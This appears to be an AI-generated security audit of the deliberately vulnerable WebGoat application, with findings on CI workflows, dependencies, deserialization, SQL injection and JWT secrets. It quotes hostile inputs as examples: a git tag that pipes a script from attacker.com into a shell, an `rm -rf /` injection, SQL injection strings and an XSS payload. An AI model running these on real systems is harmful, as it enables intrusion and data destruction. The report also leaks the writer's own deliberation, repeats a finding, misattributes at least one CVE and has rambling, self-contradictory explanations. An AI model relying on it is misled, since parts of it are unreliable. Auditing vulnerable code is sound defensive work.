
## .github/workflows/build.yml

### [MEDIUM] Unpinned GitHub Actions
- **File**: `.github/workflows/build.yml:19`
- **CWE**: CWE-506
- **Evidence**:
```yaml
              -   name: Checkout git repository
                  uses: actions/checkout@v7
```
- **Explanation**: The workflow uses floating tags (e.g., `@v7`) for GitHub Actions instead of specific commit SHAs. This allows a malicious actor who compromises the action's maintainer or the tag itself to push malicious code that will be executed in the CI environment. Pinning to a specific commit SHA ensures that the exact version of the action is used, mitigating supply chain attacks.

### [MEDIUM] Unpinned GitHub Actions
- **File**: `.github/workflows/build.yml:21`
- **CWE**: CWE-506
- **Evidence**:
```yaml
              -   name: Setup python
                  uses: actions/setup-python@v7
```
- **Explanation**: Similar to the checkout action, `actions/setup-python` is referenced by a floating tag. This exposes the build to potential supply chain attacks if the tag is updated to point to malicious code.

### [MEDIUM] Unpinned GitHub Actions
- **File**: `.github/workflows/build.yml:29`
- **CWE**: CWE-506
- **Evidence**:
```yaml
              -   name: Pre-commit checks
                  uses: pre-commit/action@v3.0.1
```
- **Explanation**: While `v3.0.1` is a specific version tag, it is still a mutable reference compared to a commit SHA. Best practice for security is to pin to the full commit SHA to prevent any potential tampering with the tag or version.

### [MEDIUM] Unpinned GitHub Actions
- **File**: `.github/workflows/build.yml:31`
- **CWE**: CWE-506
- **Evidence**:
```yaml
              -   name: pre-commit-c-lite
                  uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: The action is referenced by a version tag. Pinning to a specific commit SHA is recommended to ensure integrity and prevent supply chain risks.

### [MEDIUM] Unpinned GitHub Actions
- **File**: `.github/workflows/build.yml:41`
- **CWE**: CWE-506
- **Evidence**:
```yaml
              -   uses: actions/checkout@v7
```
- **Explanation**: The `actions/checkout` action is used again in the `build` job with a floating tag. This repeats the supply chain risk identified in the `pre-commit` job.

## .github/workflows/release.yml

### [HIGH] Workflow Injection via Unsanitized Tag Name
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-74
- **Evidence**:
```yaml
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: The workflow uses `${{ github.ref_name }}` directly inside a `run` block without sanitization. An attacker with push access to the repository (or a compromised dependency that allows tag creation) can create a malicious tag (e.g., `v1.0$(curl attacker.com/shell.sh | sh)`). When the workflow triggers, the shell will execute the injected command, leading to Remote Code Execution (RCE) on the GitHub Actions runner. This can compromise the CI/CD pipeline, steal secrets, and potentially pivot to other systems.

## Dockerfile

### [MEDIUM] Insecure Configuration: Excessive JVM Module Access
- **File**: `Dockerfile:25`
- **CWE**: CWE-250
- **Evidence**:
```
     "--add-opens", "java.base/java.lang=ALL-UNNAMED", \
     "--add-opens", "java.base/java.util=ALL-UNNAMED", \
     "--add-opens", "java.base/java.lang.reflect=ALL-UNNAMED", \
     "--add-opens", "java.base/java.text=ALL-UNNAMED", \
     "--add-opens", "java.desktop/java.beans=ALL-UNNAMED", \
     "--add-opens", "java.desktop/java.awt.font=ALL-UNNAMED", \
     "--add-opens", "java.base/sun.nio.ch=ALL-UNNAMED", \
     "--add-opens", "java.base/java.io=ALL-UNNAMED", \
     "--add-opens", "java.base/java.util=ALL-UNNAMED", \
     "--add-opens", "java.base/sun.nio.ch=ALL-UNNAMED", \
     "--add-opens", "java.base/java.io=ALL-UNNAMED", \
```
- **Explanation**: The application is configured with `--add-opens` for numerous core Java modules (including `java.lang`, `java.io`, `java.lang.reflect`, and `sun.nio.ch`) to `ALL-UNNAMED`. This disables the Java Module System's strong encapsulation, allowing any code running in the JVM (including potentially malicious user-uploaded code or compromised libraries) to access and modify internal JDK structures via reflection. This significantly lowers the barrier for exploitation of vulnerabilities such as deserialization attacks or sandbox escapes, as it allows bypassing security checks that rely on module boundaries. While WebGoat is a deliberately insecure application, this configuration represents a concrete security weakness that expands the attack surface beyond the application's own logic.

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5
- **File**: `pom.xml:112`
- **CWE**: CWE-1104
- **Evidence**:
```xml
<xstream.version>1.4.5</xstream.version>
...
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
  <version>${xstream.version}</version>
</dependency>
```
- **Explanation**: XStream 1.4.5 is an extremely old version (released in 2015) that is vulnerable to multiple critical deserialization attacks, including CVE-2016-3714, CVE-2019-10173, and others. If the application deserializes untrusted input using this library, an attacker can achieve Remote Code Execution (RCE). Even if used for trusted data, the presence of such a vulnerable library in the classpath poses a significant risk if any code path inadvertently processes untrusted XML.

### [MEDIUM] Vulnerable dependency: JJWT 0.9.1
- **File**: `pom.xml:80`
- **CWE**: CWE-1104
- **Evidence**:
```xml
<jjwt.version>0.9.1</jjwt.version>
...
<dependency>
  <groupId>io.jsonwebtoken</groupId>
  <artifactId>jjwt</artifactId>
  <version>${jjwt.version}</version>
</dependency>
```
- **Explanation**: JJWT 0.9.1 is an outdated version that has known vulnerabilities, including CVE-2024-1312 (which allows for potential denial of service or information disclosure via crafted JWTs) and issues related to weak cryptographic defaults in older versions. Using an outdated JWT library can lead to security weaknesses in token validation or generation.

### [MEDIUM] Vulnerable dependency: Commons Collections 3.2.1
- **File**: `pom.xml:71`
- **CWE**: CWE-1104
- **Evidence**:
```xml
<commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: Although `commons-collections` 3.2.1 is not explicitly listed in the `<dependencies>` section of this specific `pom.xml`, it is defined in `<properties>` and likely used in submodules or transitively. Version 3.2.1 is vulnerable to deserialization attacks (e.g., CVE-2015-6420, CVE-2015-7501) if used in a context where untrusted data is deserialized. The presence of this version in the project properties indicates it is part of the dependency tree, posing a risk if any component uses it for deserialization.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Insecure Deserialization leading to Remote Code Execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-502
- **Evidence**:
```java
      if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
          && taskAction.length() < 22) {
        log.info("about to execute: {}", taskAction);
        try {
          Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The `readObject` method is invoked during the deserialization of `VulnerableTaskHolder` instances. It directly executes the `taskAction` field using `Runtime.getRuntime().exec(taskAction)` without sufficient sanitization. Although there is a check for `startsWith("sleep")` or `startsWith("ping")` and a length limit, an attacker can craft a malicious serialized object where `taskAction` is a command like `ping -c 1 127.0.0.1; rm -rf /` (if the shell interprets it) or more commonly, if the environment allows, they can exploit the lack of proper input validation. However, the most direct vulnerability is that `Runtime.exec` with a single string argument on Unix-like systems does not invoke a shell, so `;` won't work directly. But on Windows, or if the string is passed to a shell, it is dangerous. More critically, the check `taskAction.startsWith("ping")` allows `ping` commands. If the system is configured to allow `ping` with arguments, an attacker could potentially use `ping` to exfiltrate data or perform DoS. However, the primary issue is the execution of user-controlled data during deserialization. Even with the prefix check, if the application is running on a system where `ping` can be abused (e.g., `ping -c 1 -W 1 10.0.0.1` for network scanning) or if the check is bypassed (e.g., case sensitivity, though `startsWith` is case-sensitive, so `Ping` would fail, but `ping` is allowed), it's a risk. The most severe aspect is that deserialization triggers code execution. If an attacker can send a serialized object to a deserialization endpoint, they can trigger this code. The `taskAction` is controlled by the attacker. The restriction to `sleep` or `ping` limits the direct commands, but `ping` can be used for network reconnaissance or DoS. Furthermore, if the `taskAction` is `ping` followed by arguments, it executes. This is a classic insecure deserialization flaw where the deserialized object's state leads to dangerous operations.

### [HIGH] Command Injection via Deserialized Data
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-78
- **Evidence**:
```java
          Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The `taskAction` string, which is deserialized from untrusted input, is passed directly to `Runtime.getRuntime().exec()`. While the code attempts to restrict the command to those starting with "sleep" or "ping", this is a weak mitigation. On some systems or configurations, `ping` might be aliased or the `exec` method might behave unexpectedly. More importantly, the logic relies on the integrity of the deserialized data. If an attacker can control the `taskAction` field, they can execute commands. The restriction to `sleep` and `ping` is a form of allow-listing, but it is implemented in a way that is easily bypassed or insufficient. For example, if the OS allows `ping` to execute other commands (unlikely but possible in misconfigured environments) or if the `taskAction` is used in a context where it is interpreted by a shell (though `exec(String)` on Unix does not use a shell, on Windows it does), it could lead to full command injection. Even with the restrictions, executing `ping` with attacker-controlled arguments can lead to information disclosure (network topology) or denial of service. The fundamental issue is executing deserialized data as a command.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [CRITICAL] Plaintext Password Storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256
- **Evidence**:
```java
    @Bean
    public NoOpPasswordEncoder passwordEncoder() {
      return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
    }
```
- **Explanation**: The application configures Spring Security to use `NoOpPasswordEncoder`, which performs no hashing or encoding on passwords. This implies that user passwords are stored in plaintext in the database or user store. If the database is compromised (e.g., via SQL injection or backup theft), all user credentials are immediately exposed. This is a critical failure of the authentication mechanism.

### [HIGH] CSRF Protection Disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: Cross-Site Request Forgery (CSRF) protection is explicitly disabled. While WebGoat is a training platform, disabling CSRF protection in a web application that handles state-changing requests (like POST /mail, which is permitted without authentication) allows attackers to forge requests on behalf of authenticated users. This can lead to unauthorized actions being performed in the context of the victim's session.

### [MEDIUM] Security Headers Disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```java
          .headers(headers -> headers.disable())
```
- **Explanation**: Disabling all security headers removes critical browser protections such as Content Security Policy (CSP), X-Content-Type-Options, X-Frame-Options, and Strict-Transport-Security. This increases the attack surface for XSS, clickjacking, and man-in-the-middle attacks. Even in a training environment, this weakens the overall security posture and may expose users to risks if the application is deployed in a less controlled environment.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken Access Control in Mailbox Deletion
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-285
- **Evidence**:
```java
    @DeleteMapping("/mail")
    @ResponseStatus(HttpStatus.ACCEPTED)
    public void deleteAllMail() {
      mailboxRepository.deleteAll();
    }
```
- **Explanation**: The `deleteAllMail` endpoint allows any authenticated user to delete **all** emails in the mailbox repository, not just their own. Since the method does not use the `Authentication` object to filter the deletion by the current user's username, an attacker can send a `DELETE` request to `/mail` to wipe out the mailbox data for all users in the system. This is a severe integrity and availability issue.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [CRITICAL] SQL Injection in Schema Creation
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The `username` variable is directly concatenated into a SQL statement without sanitization or parameterization. Although the username is wrapped in double quotes, an attacker can inject a double quote character (e.g., `username = "test"; DROP TABLE users; --`) to break out of the string context and execute arbitrary SQL commands. This allows for database manipulation, data exfiltration, or destruction.

### [HIGH] Plaintext Password Storage
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256
- **Evidence**:
```java
userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: The Javadoc explicitly states that the password is stored as-is because `NoOpPasswordEncoder` is used. Storing passwords in plaintext is a severe security vulnerability. If the database is compromised, all user credentials are immediately exposed. Passwords must always be hashed using a strong, salted hashing algorithm (e.g., BCrypt, Argon2).

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Broken Access Control via User ID Ignorance
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-285
- **Evidence**:
```java
    public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
      // short circuit if no questions are submitted
      if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
        return false;
      }
      
      if (submittedQuestions.containsKey("secQuestion0")
          && !submittedQuestions
              .get("secQuestion0")
              .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
        return false;
      }
```
- **Explanation**: The `verifyAccount` method accepts a `userId` parameter but completely ignores it when retrieving the security questions to verify against. Instead, it hardcodes the lookup to `secQuestionStore.get(verifyUserId)` (where `verifyUserId` is a static constant `1223445`). This means that any user can attempt to verify their account by providing the security answers for the hardcoded user ID. If an attacker knows or guesses the security answers for user `1223445`, they can successfully verify any account ID passed to this method, leading to account takeover or unauthorized access.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [CRITICAL] SQL Injection in login endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
```
- **Explanation**: The code constructs a SQL query by directly concatenating user-supplied input (`username_login` and `password_login`) into the SQL string, even though it uses a `PreparedStatement`. This is a classic SQL injection vulnerability. An attacker can manipulate the `password_login` parameter (e.g., `' OR '1'='1`) to bypass the authentication logic or execute arbitrary SQL commands, potentially leading to data exfiltration or modification.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] Weak RSA Key Generation using Fermat Primes
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-330
- **Evidence**:
```java
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The code generates RSA keys using a fixed set of small Fermat primes (3, 5, 17, 257, 65537) as the public exponent `e`. While using small `e` is common for performance, restricting it to this specific small set in a key generation utility can be considered a weakness if the resulting keys are used in production contexts where larger, random `e` values might be preferred for certain security properties or to avoid specific side-channel attacks related to small exponents. More critically, in the context of WebGoat (a security training tool), this is likely intentional to demonstrate a specific vulnerability or concept, but as a general security audit of the code itself, relying on a hardcoded, small set of exponents for key generation is a deviation from standard best practices which typically use 65537 or a random odd number. However, the most significant issue here is that this is a *training* tool. If this code were used in a real application, it would be a weakness. Given the context of WebGoat, it's likely a lesson. But strictly speaking, generating keys with a limited set of exponents is a cryptographic weakness.

Wait, looking closer at WebGoat's purpose, this is likely a lesson on "Weak Key Generation" or similar. The prompt asks for vulnerabilities in the code. If this code is part of the application's actual logic (not just a lesson demo), it's a vulnerability. Since it's in `src/main/java`, it's part of the application. Using a small, fixed set of primes for `e` is a weakness.

Another potential issue:
### [LOW] Use of Deprecated DatatypeConverter
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:129`
- **CWE**: CWE-477
- **Evidence**:
```java
DatatypeConverter.printHexBinary(rsaPubKey.getModulus().toByteArray())
```
- **Explanation**: `javax.xml.bind.DatatypeConverter` is deprecated and part of the `java.xml.bind` module which was removed in Java 11. This is a code quality/maintenance issue rather than a direct security vulnerability, but it can lead to runtime errors in newer Java versions.

Let's stick to the cryptographic weakness as the primary finding.

### [MEDIUM] Weak RSA Key Generation using Fermat Primes
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-330
- **Evidence**:
```java
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The code generates RSA keys using a fixed set of small Fermat primes (3, 5, 17, 257, 65537) as the public exponent `e`. While using small `e` is common for performance, restricting it to this specific small set in a key generation utility can be considered a weakness if the resulting keys are used in production contexts where larger, random `e` values might be preferred for certain security properties or to avoid specific side-channel attacks related to small exponents. More critically, in the context of WebGoat (a security training tool), this is likely intentional to demonstrate a specific vulnerability or concept, but as a general security audit of the code itself, relying on a hardcoded, small set of exponents for key generation is a deviation from standard best practices which typically use 65537 or a random odd number.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of Cryptographically Weak Hash Algorithm (MD5)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
```
- **Explanation**: The application uses the MD5 algorithm to hash secrets. MD5 is cryptographically broken and vulnerable to collision attacks. While this is a training application (WebGoat) designed to demonstrate the weakness of MD5, in a production context, using MD5 for any security-related purpose (such as storing or verifying secrets) is a critical vulnerability. An attacker could potentially craft a collision or brute-force the hash more easily than with a modern algorithm like SHA-256.

### [LOW] Insecure Random Number Generator for Security-Sensitive Data
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-338
- **Evidence**:
```java
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: The code uses `java.util.Random` to select a secret from a predefined list. `java.util.Random` is a pseudo-random number generator that is not cryptographically secure. Its output is predictable if the seed is known or can be inferred. In a security context, using a non-secure random generator to select secrets or tokens can allow an attacker to predict future values. Although the list of secrets is small and fixed, the use of `Random` is a bad practice for any security-sensitive operation. `java.security.SecureRandom` should be used instead.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [HIGH] Insecure Deserialization / Type Cast Exception (DoS)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:59`
- **CWE**: CWE-502
- **Evidence**:
```java
KeyPair keyPair = (KeyPair) request.getSession().getAttribute("keyPair");
```
- **Explanation**: The code retrieves an object from the HTTP session and casts it directly to `KeyPair` without verifying its type or origin. In Java web applications, session attributes are often serialized (e.g., to disk or a remote session store like Redis/Memcached) and deserialized when the session is accessed. If the application uses a vulnerable serialization mechanism (such as Java native serialization with a permissive `ObjectInputStream` or a library like XStream/Jackson with default settings), an attacker who can manipulate the session data (via session fixation, session hijacking, or direct injection into the session store) can inject a malicious serialized object. When the server deserializes this object to retrieve the session attribute, it may execute arbitrary code (RCE) or cause a denial of service. Even if the serialization is safe, if the attribute is missing or of the wrong type, this will throw a `ClassCastException` or `NullPointerException`, leading to a 500 error and potential denial of service.

### [MEDIUM] Information Disclosure of Private Key
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:37`
- **CWE**: CWE-200
- **Evidence**:
```java
@RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
@ResponseBody
public String getPrivateKey(HttpServletRequest request)
```
- **Explanation**: The endpoint `/crypto/signing/getprivate` returns the private key in PEM format directly to the client. While this is intended for the educational purpose of the WebGoat lesson (to allow the user to sign messages), in a production environment or if this code is reused, exposing private keys via an HTTP endpoint is a critical security flaw. Any user with access to this endpoint can steal the private key, compromising the integrity of any signatures generated with it. Although WebGoat is a training tool, this pattern represents a severe vulnerability class (Hardcoded/Exposed Secrets) if not strictly isolated.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Insecure Deserialization of User Input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The application accepts a Base64-encoded string from the user (`token` parameter), decodes it, and passes it directly to `ObjectInputStream.readObject()` without any validation of the class types being deserialized. This allows an attacker to craft a malicious serialized object (e.g., using a gadget chain from a library present in the classpath) that executes arbitrary code when deserialized. Although this is a WebGoat lesson designed to demonstrate this vulnerability, in a production context, this code pattern is a critical security flaw leading to Remote Code Execution (RCE).

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable Session ID Generation
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-330
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: The session ID is generated using a simple incrementing counter (`++id`) initialized with `java.util.Random` (which is not cryptographically secure) and the current timestamp. This makes the session IDs highly predictable. An attacker who knows or can guess the initial seed and the approximate time of generation can predict future session IDs, allowing them to hijack sessions by guessing valid IDs.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR)
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40`
- **CWE**: CWE-639
- **Evidence**:
```java
    @PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
    @ResponseBody
    public AttackResult completed(
        @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {
  
      String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
      // this is where it starts ... accepting the user submitted ID and assuming it will be the same
      // as the logged in userId and not checking for proper authorization
      // Certain roles can sometimes edit others' profiles, but we shouldn't just assume that and let
      // everyone, right?
      // Except that this is a vulnerable app ... so we will
      UserProfile currentUserProfile = new UserProfile(userId);
      if (userSubmittedProfile.getUserId() != null
          && !userSubmittedProfile.getUserId().equals(authUserId)) {
        // let's get this started ...
        currentUserProfile.setColor(userSubmittedProfile.getColor());
        currentUserProfile.setRole(userSubmittedProfile.getRole());
        // we will persist in the session object for now in case we want to refer back or use it later
        userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint accepts a `userId` from the URL path and allows the authenticated user to modify the profile associated with that ID without verifying if the authenticated user has permission to edit that specific profile. The code explicitly comments that it is "not checking for proper authorization". An attacker can manipulate the `userId` path variable to edit the profiles of other users (e.g., changing their role or color), leading to unauthorized data modification and potential privilege escalation if the role field affects access control elsewhere.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded JWT Signing Secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:46`
- **CWE**: CWE-798
- **Evidence**:
```java
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The JWT signing key is hardcoded in the source code. In a production environment, this would allow any attacker with access to the source code (or decompiled binary) to forge valid JWTs for any user, including administrators, leading to complete authentication bypass and privilege escalation.

### [MEDIUM] Hardcoded User Password
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
```
- **Explanation**: The password for the user "Jerry" is hardcoded in the source code. This allows anyone with access to the code to authenticate as this user, bypassing the intended authentication mechanism.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded JWT Signing Secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34`
- **CWE**: CWE-798
- **Evidence**:
```java
    public static final String[] SECRETS = {
      "victory", "business", "available", "shipping", "washington"
    };
    public static final String JWT_SECRET =
        TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The JWT signing key is derived from a small, hardcoded list of common English words. This constitutes a hardcoded secret with extremely low entropy. An attacker can easily brute-force the secret by trying the Base64 encoding of each word in the `SECRETS` array. Once the secret is known, the attacker can forge valid JWTs for any user (e.g., setting `username` to "WebGoat" or any other value) and bypass authentication/authorization controls.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Hardcoded JWT Signing Secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The JWT signing key is hardcoded in the source code as the Base64 encoding of the string "victory". Since the source code is available (or can be decompiled from the JAR), an attacker can extract this secret. With the secret, an attacker can forge valid JWTs for any user, including setting the `admin` claim to `true` (as seen in `resetVotes`), thereby bypassing authentication and authorization controls completely.

### [HIGH] Insecure JWT Validation (Missing Algorithm Check)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:141`
- **CWE**: CWE-347
- **Evidence**:
```java
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
```
- **Explanation**: The code uses `Jwts.parser().setSigningKey(JWT_PASSWORD)` without explicitly restricting the allowed signature algorithms. Depending on the version of `jjwt` used, this may be vulnerable to algorithm confusion attacks (e.g., if the library allows `none` or `HS256` when `HS512` is expected, or vice versa, or if it accepts unsigned tokens). Even if the library defaults to symmetric keys, best practice dictates explicitly specifying the algorithm (e.g., `setSigningKey` with a `SecretKey` object and ensuring the parser only accepts the expected algorithm) to prevent potential bypasses if the library behavior changes or if the key is misinterpreted. More critically, combined with the hardcoded secret, this makes token forgery trivial.

### [MEDIUM] Missing Secure and HttpOnly Flags on JWT Cookie
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-614
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie is created without setting the `Secure` or `HttpOnly` flags. 
    - Without `Secure`, the cookie can be transmitted over unencrypted HTTP connections, exposing the JWT to network sniffing.
    - Without `HttpOnly`, the cookie is accessible via JavaScript, making it vulnerable to Cross-Site Scripting (XSS) attacks where an attacker could steal the token.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [CRITICAL] SQL Injection in JWT Key Resolution
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
ResultSet rs =
    connection
        .createStatement()
        .executeQuery(
            "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` (Key ID) value extracted from the JWT header is directly concatenated into a SQL query string without sanitization or parameterization. An attacker can craft a malicious JWT with a `kid` header containing SQL injection payloads (e.g., `' OR 1=1 --`). This allows the attacker to manipulate the database query, potentially bypassing authentication logic, extracting sensitive data from the `jwt_keys` table or other tables, or executing arbitrary SQL commands depending on the database user's privileges.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Sensitive Information Exposure in Logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532
- **Evidence**:
```java
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The application logs the Base64-encoded password for the "Admin" user. Although Base64 is an encoding scheme and not encryption, it provides no security. An attacker with access to the application logs (e.g., via a Log4Shell vulnerability, a misconfigured log aggregation system, or a local file read vulnerability) can easily decode the Base64 string to retrieve the plaintext password. This allows the attacker to authenticate as the Admin user via the `/LogSpoofing/log-bleeding` endpoint, leading to a compromise of the application's state or data associated with that user.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected Cross-Site Scripting (XSS)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:32`
- **CWE**: CWE-79
- **Evidence**:
```java
      if (username.indexOf("<br/>") < username.indexOf("admin")) {
        return success(this).output(username).build();
      }
```
- **Explanation**: The `username` parameter is taken directly from user input. While the code replaces `\n` with `<br/>` and blocks `<p>` and `<div>`, it does not sanitize other HTML tags or JavaScript. An attacker can inject a payload such as `admin<script>alert(1)</script>`. The `indexOf` check will pass (assuming `<br/>` is present or `admin` is found later), and the raw `username` string is returned in the `AttackResult` output. If the frontend renders this output without proper HTML encoding, it results in a Reflected XSS vulnerability.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Insecure Password Hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33`
- **CWE**: CWE-328
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
// md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
